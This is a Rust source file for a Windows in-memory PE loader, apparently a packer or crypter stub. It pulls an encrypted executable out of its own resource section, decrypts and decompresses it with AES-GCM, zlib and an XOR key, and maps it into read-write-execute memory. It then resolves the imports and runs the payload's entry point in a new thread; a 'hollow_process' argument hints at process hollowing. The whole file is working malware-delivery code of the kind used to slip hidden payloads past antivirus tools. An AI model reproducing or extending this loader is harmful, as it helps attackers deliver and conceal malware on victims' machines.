

use anyhow::{Result, bail, Context, anyhow};

use aes_gcm::{Aes256Gcm, Nonce, KeyInit, aead::{Aead, generic_array::GenericArray}};

use flate2::read::ZlibDecoder;
use std::{
    ptr, env, mem,
    fs::File, 
    ffi::CStr, 
    io::{Read, Seek, SeekFrom}
};

use winapi::um::memoryapi::{VirtualAlloc, VirtualProtect};
use winapi::um::winnt::*;
use winapi::um::errhandlingapi::GetLastError;

use winapi::um::processthreadsapi::CreateThread;
use winapi::ctypes::c_void;
use winapi::um::synchapi::WaitForSingleObject;
use winapi::um::winbase::INFINITE;

use std::ffi::CString;
use winapi::um::libloaderapi::{LoadLibraryA, GetProcAddress};



use modules::pe_parser::PEFile;




// Extract the embedded payload from .rsrc section

fn Xtract() -> Result<(Vec<u8>, String)> {

    let exe_path = env::current_exe().context("Failed to get the executable path")?;
    let pe = PEFile::from_file(&exe_path).context("Failed to parse the PE file")?;


    let target_section = pe.sections.iter()
        .find(|section| section.Name.starts_with(b".rsrc"))
        .context("[!] .rsrc section is not found")?;
    
    let section_name = String::from_utf8_lossy(&target_section.Name);
    let raw_offset = target_section.PointerToRawData as usize;
    let raw_size = target_section.SizeOfRawData as usize;

    println!("[+] Found section: '{}'", section_name.trim_end_matches('\0'));
    println!("    Raw offset: 0x{:X}", raw_offset);
    println!("    Raw size: {} bytes", raw_size);

    let mut file = File::open(&exe_path)?;

    file.seek(SeekFrom::Start(raw_offset as u64))
        .context("Failed to seek to .rsrc section")?;

    let mut section_data = vec![0u8; raw_size];
    file.read_exact(&mut section_data)
        .context("Failed to read .rsrc section")?;


    // Find DATA marker
    let data_pos = section_data.windows(4)
        .position(|window| window == b"DATA")
        .context("DATA marker not found in .rsrc section")?;
    
    // Extract payload size
    let size_start = data_pos + 4;
    if size_start + 4 > section_data.len() {
        anyhow::bail!("Invalid payload size field");
    }
    
    let payload_size = u32::from_le_bytes([
        section_data[size_start],
        section_data[size_start + 1],
        section_data[size_start + 2],
        section_data[size_start + 3],
    ]) as usize;
    
    let payload_start = size_start + 4;
    let payload_end = payload_start + payload_size;
    
    
    let encrypted_payload = &section_data[payload_start..payload_end];
    

    // Find ARGS marker after payload
    
    let args_pos = section_data[payload_end..].windows(4)
        .position(|window| window == b"ARGS")
        .map(|pos| pos + payload_end)
        .context("ARGS marker not found")?;

    let args_size_start = args_pos + 4;
    if args_size_start + 4 > section_data.len() {
        anyhow::bail!("Invalid args size field");
    }

    let args_size = u32::from_le_bytes([
        section_data[args_size_start],
        section_data[args_size_start + 1],
        section_data[args_size_start + 2],
        section_data[args_size_start + 3],
    ]) as usize;

    let args_start = args_size_start + 4;
    let args_end = args_start + args_size;

    if args_end > section_data.len() {
        anyhow::bail!("Args extraction out of bounds");
    }

    let args_bytes = &section_data[args_start..args_end];
    let hollow_process = String::from_utf8_lossy(args_bytes).to_string();




    // Find KEY marker after payload
    let key_pos = section_data[args_end..].windows(4)
        .position(|window| window == b"KEY_")
        .map(|pos| pos + args_end)
        .context("KEY_ marker not found")?;
    
    let key_start = key_pos + 4;
    let key_end = key_start + 32;
    if key_end > section_data.len() {
        anyhow::bail!("Key extraction out of bounds");
    }
    let key: [u8; 32] = section_data[key_start..key_end].try_into()?;
    
    // Find IV marker after key
    let iv_pos = section_data[key_end..].windows(4)
        .position(|window| window == b"IV__")
        .map(|pos| pos + key_end)
        .context("IV__ marker not found")?;
    
    let iv_start = iv_pos + 4;
    let iv_end = iv_start + 12;
    if iv_end > section_data.len() {
        anyhow::bail!("IV extraction out of bounds");
    }
    let iv: [u8; 12] = section_data[iv_start..iv_end].try_into()?;
    

    
    println!("[+] Successfully extracted:");
    println!("    Payload size: {} bytes", payload_size);
    println!("    Key: {:02X?}...", &key[..8]);
    println!("    IV: {:02X?}", iv);
    
    // Now decrypt (you need to implement this)
    let decrypted = decrypt(encrypted_payload, &key, &iv)
        .context("[!] Failed to decrypt payload")?;
    
    println!("[+] Decrypted payload size: {} bytes", decrypted.len());
    
    Ok((decrypted, hollow_process))

}



// Decompress and decrypt the embedded data

fn decrypt (data: &[u8], key: &[u8; 32], iv: &[u8; 12]) -> Result<Vec<u8>> {

    let cipher = Aes256Gcm::new_from_slice(key)
            .map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to created cipher!")})?;
    let nonce  = GenericArray::from_slice(iv);

    let compressed = cipher.decrypt(nonce, data)
            .map_err(|e| {println!("[!] Error: {:?}", e);anyhow::anyhow!("[!] Failed to decrypt data!")})?;


    let mut decoder = ZlibDecoder::new(&compressed[..]);
    let mut decomp  = Vec::new();

    decoder.read_to_end(&mut decomp)?;
    let mut deobf = Vec::with_capacity(decomp.len());

    let xor_key: u8 = 0xAA;

    for byte in decomp {
            deobf.push(byte ^ xor_key)
        };

    Ok(deobf)

}



unsafe fn load_pe (pe: PEFile) -> Result<()> {

    let base = unsafe {
        VirtualAlloc(
            pe.image_base as _,
            pe.size_of_image as usize,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE
            )
    };

    if base.is_null() {
        bail!("[?] VirtualAlloc Failed to allocate memory in the current process");
    }

    println!("[+] Memory allocated successfully!");

    let image_base = base as *mut u8;




    let size_of_headers = pe.nt_headers_64.unwrap().OptionalHeader.SizeOfHeaders as usize;
    let raw_headers     = pe.raw_data[..size_of_headers].to_vec();
    
    unsafe {
        ptr::copy_nonoverlapping(raw_headers.as_ptr(), image_base, raw_headers.len())
    };

    println!("[+] Raw Headers copied into the allocated memory space");


    // Copying sections data

    for (sec, raw) in pe.sections.iter().zip(pe.raw_section_data.iter()) {

        let dest = unsafe {
            image_base.add(sec.VirtualAddress as usize)
        };

        unsafe {
            ptr::copy_nonoverlapping(raw.as_ptr(), dest, raw.len())
        };


        let virtual_size = unsafe {*sec.Misc.VirtualSize() as usize};
        if virtual_size > raw.len() {
            unsafe {
                ptr::write_bytes(
                    dest.add(raw.len()),
                    0,
                    virtual_size - raw.len()
                    )
            };
        }

        let name = std::str::from_utf8(&sec.Name)
            .unwrap_or("????")
            .trim_end_matches("\0");

        println!("[+] Mapped section {:<8} -> {:p}", name,dest);
    }



    // Apply relocations if needed

    let delta = image_base as isize - pe.image_base as isize;
    if delta == 0 { 
        println!("[*] Image loaded at preferred base, no relocations needed")
    } else {
        bail!("[!] Image was not loaded at its preferred base, relocation needed")
    };


    // Resolve the IAT

    for import in pe.imports {
        let dll_name_cstr = CString::new(import.dll_name.clone()).context("DLL name has null byte?")?;
        
        let h_module = unsafe {
            LoadLibraryA(dll_name_cstr.as_ptr())
        };

        if h_module.is_null(){
            bail!("[!] Failed to load DLL: {}", import.dll_name)
        }

        println!("     - {} Loaded successfully",import.dll_name );


        ///// Looping over function names 

        for func in &import.functions {
            let func_addr = if let Some(ref name) = func.name {
                // Named import
                let name_cstr = std::ffi::CString::new(name.clone()).context("Failed to convert the Srting function name into a CString")?;
                unsafe { winapi::um::libloaderapi::GetProcAddress(h_module, name_cstr.as_ptr()) }
            } else if let Some(ord) = func.ordinal {

                let ordinal = (ord & 0xFFFF) as u16;

                unsafe {winapi::um::libloaderapi::GetProcAddress(h_module, ordinal as usize as *const i8,)
                }
            } else {
                            continue; // Should not happen
            };


            if func_addr.is_null() {
                bail!("[!] Failed to resolve the function in {}: {:?}", import.dll_name, func.name);
            }

            // Calculate the actual address in memory (image_base + RVA)

            let iat_addr = unsafe { image_base.add(func.rva as usize) as *mut usize };

            unsafe { *iat_addr = func_addr as usize };

            println!(
                "       + Resolved {:?}    ->    {:p} at RVA 0x{:X}",
                func.name.as_deref().unwrap_or("Unknown"),
                func_addr,
                func.rva
            );
        }


    }

   ///////////////////////// SECTIONS PROTECTIONS

    for section in pe.sections {
        let size = unsafe { *section.Misc.VirtualSize() };
        let section_base = unsafe { image_base.add(section.VirtualAddress as usize) };
        let section_size = std::cmp::max(size as usize, section.SizeOfRawData as usize);

        // Determine protection based on section characteristics
        let protect = if section.Characteristics & IMAGE_SCN_MEM_EXECUTE != 0 {
            if section.Characteristics & IMAGE_SCN_MEM_WRITE != 0 {
                PAGE_EXECUTE_READWRITE
            } else if section.Characteristics & IMAGE_SCN_MEM_READ != 0 {
                PAGE_EXECUTE_READ
            } else {
                PAGE_EXECUTE
            }
        } else {
            // Non-executable sections
            if section.Characteristics & IMAGE_SCN_MEM_WRITE != 0 {
                PAGE_READWRITE
            } else if section.Characteristics & IMAGE_SCN_MEM_READ != 0 {
                PAGE_READONLY
            } else {
                PAGE_NOACCESS
            }
        };

        let mut old_protect = 0;
        
        unsafe {
            if VirtualProtect(
                section_base as *mut _,
                section_size,
                protect,
                &mut old_protect
            ) == 0 {
                let error = GetLastError();
                eprintln!("[!] Failed to set protection for section {}: Error {}", 
                    std::str::from_utf8(&section.Name).unwrap_or("????").trim_end_matches('\0'),
                    error);
            }
        };

        println!("[+] Set protection 0x{:X} for section {:<8} at {:p}", 
            protect,
            std::str::from_utf8(&section.Name).unwrap_or("????").trim_end_matches('\0'),
            section_base);
    }

    ////// Execution


    let entry_point = unsafe {

        image_base.add(pe.entry_point as usize)
    };



    println!("[*] Entry point at {:p}", entry_point);   

    let thread_fn: extern "system" fn(*mut c_void) -> u32 = 
        unsafe { mem::transmute(entry_point) };
    
    let thread_handle = unsafe { 
        CreateThread(
            ptr::null_mut(),
            0,
            Some(thread_fn),
            ptr::null_mut(),
            0,
            ptr::null_mut()
        )
    };
    
    if !thread_handle.is_null() {
        unsafe { WaitForSingleObject(thread_handle, INFINITE); }
    }



    Ok(())
}






fn main() -> Result<()> {

    
    println!("[*] Extracting the embedded payload ...");
    let (exe_bytes, _) = Xtract()?;

    let pe = PEFile::from_bytes(&exe_bytes)?;

    println!("[*] Loading the PE file into memory ...", );
    unsafe {load_pe(pe)}?;

    Ok(())
}